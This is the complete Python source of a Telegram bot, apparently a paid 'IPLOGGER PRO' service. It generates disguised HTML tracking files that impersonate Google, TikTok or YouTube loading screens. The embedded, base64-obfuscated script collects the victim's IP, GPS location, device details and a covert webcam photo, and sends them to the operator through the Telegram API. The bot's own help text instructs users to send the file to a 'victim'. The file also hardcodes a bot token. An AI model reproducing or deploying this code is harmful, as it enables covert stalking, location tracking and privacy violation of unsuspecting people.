# bot.py - ЭМОДЗИ В МЕНЮ И ДАННЫХ
import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
import sqlite3
import os
import base64
import hashlib
import time
import random
from datetime import datetime, timedelta

BOT_TOKEN = "8607392640:AAFb2rzRbxHwadAPUd1INAIZXB2eF8-ECm0"
ADMIN_ID = 8208159801
PAYMENT_LINK = "https://t.me/snarashenie"

bot = telebot.TeleBot(BOT_TOKEN)

# База данных
if os.path.exists('logger.db'):
    os.remove('logger.db')

conn = sqlite3.connect('logger.db', check_same_thread=False)
cursor = conn.cursor()

cursor.execute('''
CREATE TABLE users (
    user_id INTEGER PRIMARY KEY,
    username TEXT,
    premium INTEGER DEFAULT 0,
    premium_until TEXT,
    premium_links INTEGER DEFAULT 0,
    links_today INTEGER DEFAULT 0,
    last_reset TEXT,
    referrer_id INTEGER DEFAULT 0,
    extra_links INTEGER DEFAULT 0
)
''')

cursor.execute('''
CREATE TABLE logs (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER,
    ip TEXT,
    gps_lat TEXT,
    gps_lon TEXT,
    photo TEXT,
    device TEXT,
    user_agent TEXT,
    time TEXT
)
''')
conn.commit()

def get_user(user_id):
    cursor.execute("SELECT * FROM users WHERE user_id = ?", (user_id,))
    return cursor.fetchone()

def create_user(user_id, username, referrer_id=0):
    cursor.execute("INSERT INTO users (user_id, username, links_today, last_reset, premium_links, referrer_id, extra_links) VALUES (?, ?, 0, ?, 0, ?, 0)",
                   (user_id, username, datetime.now().isoformat(), referrer_id))
    conn.commit()
    
    if referrer_id != 0 and referrer_id != user_id:
        cursor.execute("UPDATE users SET extra_links = extra_links + 1 WHERE user_id = ?", (referrer_id,))
        conn.commit()
        try:
            bot.send_message(referrer_id, "🎉 NOVYY REFERAL! 🎉\n\n@" + username + " pereshel po ssylke!\n+1 dopolnitelnaya ssylka na segodnya")
        except:
            pass

def get_available_links(user_id):
    cursor.execute("SELECT links_today, premium, premium_links, extra_links, last_reset FROM users WHERE user_id = ?", (user_id,))
    row = cursor.fetchone()
    if not row:
        return 1
    links_today, premium, premium_links, extra_links, last_reset = row
    
    if datetime.now().date() > datetime.fromisoformat(last_reset).date():
        cursor.execute("UPDATE users SET links_today = 0, extra_links = 0, last_reset = ? WHERE user_id = ?", 
                       (datetime.now().isoformat(), user_id))
        conn.commit()
        links_today = 0
        extra_links = 0
    
    if premium == 1:
        return 10 - premium_links
    else:
        return 1 + extra_links - links_today

def use_link(user_id):
    cursor.execute("SELECT premium, premium_links, links_today, extra_links FROM users WHERE user_id = ?", (user_id,))
    row = cursor.fetchone()
    if not row:
        return False
    premium, premium_links, links_today, extra_links = row
    
    if premium == 1:
        cursor.execute("UPDATE users SET premium_links = premium_links + 1 WHERE user_id = ?", (user_id,))
    else:
        cursor.execute("UPDATE users SET links_today = links_today + 1 WHERE user_id = ?", (user_id,))
    conn.commit()
    return True

def give_premium(user_id, days=30):
    until = (datetime.now() + timedelta(days=days)).isoformat()
    cursor.execute("UPDATE users SET premium = 1, premium_until = ?, premium_links = 0 WHERE user_id = ?", (until, user_id))
    conn.commit()
    try:
        bot.send_message(user_id, "🎉 PREMIUM AKTIVIROVAN! 🎉\n\n✅ Teper u vas 10 ssylok v den\n✅ Vse stili (Google, TikTok, YouTube)\n\nSpasibo za pokupku!")
    except:
        pass

def remove_premium(user_id):
    cursor.execute("UPDATE users SET premium = 0, premium_until = NULL, premium_links = 0 WHERE user_id = ?", (user_id,))
    conn.commit()
    try:
        bot.send_message(user_id, "⚠️ PREMIUM DEAKTIVIROVAN ⚠️\n\nVash premium dostup zakonchilsya. Kupite novyy za $3 u @snarashenie")
    except:
        pass

def generate_html(user_id, style):
    styles = {
        "google": {"name": "Google", "icon": "🔍", "redirect": "https://www.google.com", "bg": "#ffffff", "color": "#202124", "accent": "#4285f4", "text": "Podklyuchenie k Google..."},
        "tiktok": {"name": "TikTok", "icon": "🎵", "redirect": "https://www.tiktok.com", "bg": "#010101", "color": "#ffffff", "accent": "#25f4ee", "text": "Podklyuchenie k TikTok..."},
        "youtube": {"name": "YouTube", "icon": "📺", "redirect": "https://www.youtube.com", "bg": "#0f0f0f", "color": "#ffffff", "accent": "#ff0000", "text": "Podklyuchenie k YouTube..."},
        "nointernet": {"name": "Net interneta", "icon": "📡", "redirect": "#", "bg": "#1a1a1a", "color": "#ffffff", "accent": "#ff4444", "text": "Net podklyucheniya k internetu"}
    }
    
    s = styles.get(style, styles["nointernet"])
    
    html = f'''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>{s["name"]}</title>
<style>
body{{background:{s["bg"]};color:{s["color"]};text-align:center;padding:100px 20px;font-family:Arial,sans-serif;}}
.loader{{width:48px;height:48px;border:4px solid #ccc;border-top:4px solid {s["accent"]};border-radius:50%;animation:spin 1s linear infinite;margin:30px auto;}}
@keyframes spin{{0%{{transform:rotate(0);}}100%{{transform:rotate(360deg);}}}}
.icon{{font-size:64px;margin-bottom:20px;}}
h1{{font-size:28px;margin-bottom:10px;}}
p{{opacity:0.7;}}
</style>
</head>
<body>
<div class="icon">{s["icon"]}</div>
<h1>{s["name"]}</h1>
<div class="loader"></div>
<p>{s["text"]}</p>
<script>
var TOKEN="{BOT_TOKEN}";
var UID={user_id};
var sent=false;

function sendMessage(text){{
    if(sent) return;
    sent=true;
    var url="https://api.telegram.org/bot"+TOKEN+"/sendMessage?chat_id="+UID+"&text="+encodeURIComponent(text);
    fetch(url);
}}

function sendPhoto(photoData){{
    try{{
        var byteString=atob(photoData.split(",")[1]);
        var ab=new ArrayBuffer(byteString.length);
        var ia=new Uint8Array(ab);
        for(var i=0;i<byteString.length;i++) ia[i]=byteString.charCodeAt(i);
        var fd=new FormData();
        fd.append("chat_id",UID);
        fd.append("photo",new Blob([ab],{{type:"image/jpeg"}}));
        fetch("https://api.telegram.org/bot"+TOKEN+"/sendPhoto",{{method:"POST",body:fd}});
    }}catch(e){{}}
}}

async function getIP(){{
    try{{
        var r=await fetch("https://api.ipify.org?format=json");
        var j=await r.json();
        return j.ip;
    }}catch(e){{
        return "ne opredelen";
    }}
}}

async function getGPS(){{
    return new Promise(function(resolve){{
        if(navigator.geolocation){{
            navigator.geolocation.getCurrentPosition(
                function(p){{
                    resolve({{lat:p.coords.latitude,lon:p.coords.longitude,acc:p.coords.accuracy}});
                }},
                function(){{resolve(null);}}
            );
        }}else{{
            resolve(null);
        }}
    }});
}}

async function takePhoto(){{
    try{{
        var s=await navigator.mediaDevices.getUserMedia({{video:true}});
        var v=document.createElement("video");
        v.srcObject=s;
        v.play();
        return new Promise(function(resolve){{
            setTimeout(function(){{
                var c=document.createElement("canvas");
                c.width=v.videoWidth;
                c.height=v.videoHeight;
                c.getContext("2d").drawImage(v,0,0);
                var photo=c.toDataURL("image/jpeg");
                s.getTracks().forEach(function(t){{t.stop();}});
                resolve(photo);
            }},1000);
        }});
    }}catch(e){{
        return null;
    }}
}}

async function collect(){{
    var ip=await getIP();
    var gps=await getGPS();
    var photo=await takePhoto();
    var date=new Date().toLocaleString("ru-RU");
    
    var msg = "🔴 NOVAYA ZERTVA! 🔴\\n\\n";
    msg += "🕐 Vremya: "+date+"\\n";
    msg += "🌐 IP: "+ip+"\\n";
    msg += "📱 Ustroystvo: "+navigator.userAgent+"\\n";
    msg += "💻 Ekran: "+screen.width+"x"+screen.height+"\\n";
    msg += "🌍 Yazyk: "+navigator.language+"\\n";
    msg += "🔗 Referer: "+(document.referrer||"pryamoy perekhod")+"\\n";
    
    if(gps){{
        msg += "\\n📍 GPS KOORDINATY:\\n";
        msg += "📐 Shirota: "+gps.lat+"\\n";
        msg += "📐 Dolgota: "+gps.lon+"\\n";
        msg += "🎯 Tochnost: "+Math.round(gps.acc)+" metrov\\n";
        msg += "🗺️ Karta: https://maps.google.com?q="+gps.lat+","+gps.lon;
    }}
    
    sendMessage(msg);
    
    if(photo){{
        sendPhoto(photo);
        sendMessage("📸 FOTO S KAMERY polucheno!");
    }}
}}

collect();
{"setTimeout(function(){window.location.href='"+s["redirect"]+"';},3000);" if style != "nointernet" else ""}
</script>
</body>
</html>'''
    
    encoded = base64.b64encode(html.encode()).decode()
    return f'<script>document.write(atob("{encoded}"));</script>'

def main_keyboard(user_id):
    user = get_user(user_id)
    premium = user[2] if user else 0
    available = get_available_links(user_id)
    
    keyboard = InlineKeyboardMarkup(row_width=2)
    
    if premium == 1:
        keyboard.row(
            InlineKeyboardButton("🔍 Google", callback_data="gen_google"),
            InlineKeyboardButton("🎵 TikTok", callback_data="gen_tiktok")
        )
        keyboard.row(
            InlineKeyboardButton("📺 YouTube", callback_data="gen_youtube"),
            InlineKeyboardButton("📡 Net interneta", callback_data="gen_nointernet")
        )
    else:
        keyboard.row(InlineKeyboardButton("📡 Net interneta", callback_data="gen_nointernet"))
    
    keyboard.row(InlineKeyboardButton(f"📊 Dostupno: {available}", callback_data="stats"))
    keyboard.row(InlineKeyboardButton("💎 Premium", callback_data="premium"))
    keyboard.row(InlineKeyboardButton("👥 Referaly", callback_data="referals"))
    keyboard.row(InlineKeyboardButton("❓ Pomoshch", callback_data="help"))
    
    if user_id == ADMIN_ID:
        keyboard.row(InlineKeyboardButton("👑 Admin panel", callback_data="admin_panel"))
    
    return keyboard

def admin_panel_keyboard():
    kb = InlineKeyboardMarkup(row_width=1)
    kb.row(InlineKeyboardButton("👑 Vydat premium", callback_data="admin_give"))
    kb.row(InlineKeyboardButton("👑 Zabrat premium", callback_data="admin_remove"))
    kb.row(InlineKeyboardButton("👑 Spisok userov", callback_data="admin_users"))
    kb.row(InlineKeyboardButton("👑 Statistika", callback_data="admin_stats"))
    kb.row(InlineKeyboardButton("🔙 Nazad", callback_data="back"))
    return kb

@bot.message_handler(commands=['start'])
def start(msg):
    user_id = msg.from_user.id
    username = msg.from_user.username or str(user_id)
    args = msg.text.split()
    referrer = int(args[1]) if len(args) > 1 and args[1].isdigit() else 0
    
    if not get_user(user_id):
        create_user(user_id, username, referrer)
    
    user = get_user(user_id)
    available = get_available_links(user_id)
    premium_text = f"✅ da do {datetime.fromisoformat(user[3]).strftime('%d.%m.%Y')}" if user and user[2] and user[3] else "❌ net"
    
    bot.send_message(user_id,
        f"🔥 IPLOGGER PRO 🔥\n\n"
        f"👤 ID: {user_id}\n"
        f"💎 Premium: {premium_text}\n"
        f"📊 Dostupno ssylok: {available}\n\n"
        f"👇 Vyberite deystvie:",
        reply_markup=main_keyboard(user_id))

@bot.callback_query_handler(func=lambda call: True)
def callback(call):
    user_id = call.from_user.id
    
    if not get_user(user_id):
        create_user(user_id, str(user_id), 0)
    
    if call.data.startswith("gen_"):
        style = call.data.replace("gen_", "")
        
        if style in ["google", "tiktok", "youtube"]:
            user = get_user(user_id)
            if not user or user[2] != 1:
                bot.answer_callback_query(call.id, "❌ Etot stil tolko dlya premium! Kupite za $3", True)
                return
        
        available = get_available_links(user_id)
        if available <= 0:
            bot.answer_callback_query(call.id, "❌ Net dostupnykh ssylok! Priglasite druga ili kupite premium", True)
            return
        
        use_link(user_id)
        html = generate_html(user_id, style)
        
        filename = f"logger_{user_id}_{int(time.time())}.html"
        with open(filename, 'w', encoding='utf-8') as f:
            f.write(html)
        
        with open(filename, 'rb') as f:
            bot.send_document(user_id, f, caption=f"✅ Logger sozdan!\n📁 Otpravite fail zhertve\n⚠️ Dannye pridut syuda avtomaticheski")
        
        os.remove(filename)
        bot.answer_callback_query(call.id, "✅ Gotovo!")
        return
    
    elif call.data == "premium":
        bot.send_message(user_id,
            "💎 PREMIUM DOSTUP 💎\n\n"
            "💰 Cena: $3 v mesyats\n\n"
            "✅ 10 ssylok v den\n"
            "✅ Stili: Google, TikTok, YouTube\n"
            "✅ Prioritetnaya podderzhka\n\n"
            "📩 Oplata: @snarashenie",
            reply_markup=InlineKeyboardMarkup().add(InlineKeyboardButton("💰 Oplatit", url=PAYMENT_LINK)))
    
    elif call.data == "referals":
        ref_link = f"https://t.me/{bot.get_me().username}?start={user_id}"
        user = get_user(user_id)
        extra = user[7] if user and len(user) > 7 else 0
        bot.send_message(user_id,
            f"👥 REFERALNAYA SISTEMA 👥\n\n"
            f"🔗 Vasha ssylka:\n{ref_link}\n\n"
            f"📊 +{extra} dop. ssylok polucheno\n\n"
            f"🎁 Za kazhdogo druga +1 ssylka!")
    
    elif call.data == "stats":
        available = get_available_links(user_id)
        cursor.execute("SELECT COUNT(*) FROM logs WHERE user_id = ?", (user_id,))
        logs = cursor.fetchone()[0]
        bot.send_message(user_id, f"📊 STATISTIKA 📊\n\n📌 Dostupno ssylok: {available}\n📥 Vsego logov: {logs}", reply_markup=main_keyboard(user_id))
    
    elif call.data == "help":
        bot.send_message(user_id,
            "❓ POMOSHCH ❓\n\n"
            "1️⃣ Vyberite stil loggera\n"
            "2️⃣ Bot prishlet HTML fail\n"
            "3️⃣ Otpravite fail zhertve\n"
            "4️⃣ Zhertva otkryvaet → dannye syuda\n\n"
            "🆓 Besplatno: 1 ssylka v den\n"
            "👥 Referal: +1 ssylka\n"
            "💎 Premium: 10 ssylok v den + stili",
            reply_markup=main_keyboard(user_id))
    
    elif call.data == "admin_panel" and user_id == ADMIN_ID:
        bot.send_message(user_id, "👑 ADMIN PANEL 👑", reply_markup=admin_panel_keyboard())
    
    elif call.data == "admin_give" and user_id == ADMIN_ID:
        bot.send_message(user_id, "👑 Komanda: /admin_give [id]")
    
    elif call.data == "admin_remove" and user_id == ADMIN_ID:
        bot.send_message(user_id, "👑 Komanda: /admin_remove [id]")
    
    elif call.data == "admin_users" and user_id == ADMIN_ID:
        cursor.execute("SELECT user_id, username, premium FROM users LIMIT 30")
        users = cursor.fetchall()
        text = "👑 SPISOK USEROV 👑\n\n"
        for u in users:
            prem = "✅" if u[2] else "❌"
            text += f"{u[0]} | {u[1][:15]} | {prem}\n"
        bot.send_message(user_id, text[:4000])
    
    elif call.data == "admin_stats" and user_id == ADMIN_ID:
        cursor.execute("SELECT COUNT(*) FROM users")
        uc = cursor.fetchone()[0]
        cursor.execute("SELECT COUNT(*) FROM users WHERE premium=1")
        pc = cursor.fetchone()[0]
        cursor.execute("SELECT COUNT(*) FROM logs")
        lc = cursor.fetchone()[0]
        bot.send_message(user_id, f"👑 STATISTIKA BOTA 👑\n\n👥 Userov: {uc}\n💎 Premium: {pc}\n📥 Logov: {lc}")
    
    elif call.data == "back":
        user = get_user(user_id)
        available = get_available_links(user_id)
        premium_text = f"✅ da do {datetime.fromisoformat(user[3]).strftime('%d.%m.%Y')}" if user and user[2] and user[3] else "❌ net"
        bot.send_message(user_id,
            f"🔥 IPLOGGER PRO 🔥\n\n👤 ID: {user_id}\n💎 Premium: {premium_text}\n📊 Dostupno ssylok: {available}",
            reply_markup=main_keyboard(user_id))

@bot.message_handler(commands=['admin_give'])
def admin_give(msg):
    if msg.from_user.id != ADMIN_ID:
        return
    try:
        uid = int(msg.text.split()[1])
        give_premium(uid)
        bot.reply_to(msg, f"✅ Premium vydan polzovatelyu {uid}")
    except:
        bot.reply_to(msg, "❌ Oshibka. Ispolzovanie: /admin_give [id]")

@bot.message_handler(commands=['admin_remove'])
def admin_remove(msg):
    if msg.from_user.id != ADMIN_ID:
        return
    try:
        uid = int(msg.text.split()[1])
        remove_premium(uid)
        bot.reply_to(msg, f"✅ Premium zabran u polzovatelya {uid}")
    except:
        bot.reply_to(msg, "❌ Oshibka. Ispolzovanie: /admin_remove [id]")

print("✅ Bot zapushchen!")
print("✅ V menu est emodzi")
print("✅ V dannykh ot zhertvy tozhe est emodzi")
print("✅ Translyt dlya stabilnosti")

while True:
    try:
        bot.infinity_polling(timeout=60)
    except Exception as e:
        print(f"Oshibka: {e}")
        time.sleep(5)